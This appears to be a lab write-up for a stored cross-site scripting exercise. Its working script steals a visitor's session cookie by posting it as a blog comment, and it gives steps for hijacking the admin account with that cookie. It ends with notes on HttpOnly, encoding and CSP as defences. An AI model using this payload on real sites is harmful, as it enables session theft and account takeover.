<script>
window.addEventListener('DOMContentLoaded', function() {
  var token = document.getElementsByName('csrf')[0].value;
  var data = new FormData();
  data.append('csrf', token);
  data.append('postId', 2);
  data.append('comment', document.cookie);
  data.append('name', 'victim');
  data.append('email', 'victim@example.com');
  data.append('website', 'http://example.com');

  fetch('/post/comment', {
    method: 'POST',
    mode: 'no-cors',
    body: data
  });
});
</script>


/* 
Running arbitrarty JS in victim's browser through which we can send HTTP request to 
an attacker owned endpoint and get the cookie but for that we need Burp Suite Professional as 
that endpoint functionality is provided from Collaborator in BS.
And we dont have that kinda money to buy it so we try the other way :)

We noticed that we can execute JS from comment functionality but we get a problem related
to CSRF, we must also get the CSRF token if we are running the scipt on user behalf so 
we get that using document.getElementsByName('csrf')[0].value.
it lives in a hidden input on the comment form but our xss payload/script can read it as it
is executes from the same origin 

the CSRF token is rendered by JavaScript, so it isn't always
in the DOM right away. We wrap everything in a 'DOMContentLoaded' listener so
our payload waits until the form finishes loading before grabbing the token.


Finally,

Submit this payload inside the comment box on a clean post (update 'postId' to match
the post ID in the URL)
Refresh the blog after the simulated victim visits the page and copy their
'session' cookie from the new comment

Send 'GET /my-account' to Burp Repeater, replace/set the 'Cookie' header
with the stolen session ID, and send it to hijack the admin account.


Mitigation — HttpOnly flag:
This attack only works because document.cookie can read the victim's session
cookie. If the server sets the 'HttpOnly' flag in its 'Set-Cookie' header:
Set-Cookie: session=<value>; HttpOnly; Secure; SameSite=Lax
the browser still sends the cookie automatically on HTTP requests, but hides
it from JavaScript (document.cookie returns nothing for session), which
breaks cookie theft.

Important catch: HttpOnly stops cookie theft, NOT XSS itself. With XSS, an
attacker can still trigger actions as the victim using fetch() (since the
browser auto-attaches the cookie). The real fix for XSS is proper output
encoding/sanitization plus a strong Content Security Policy (CSP).

*/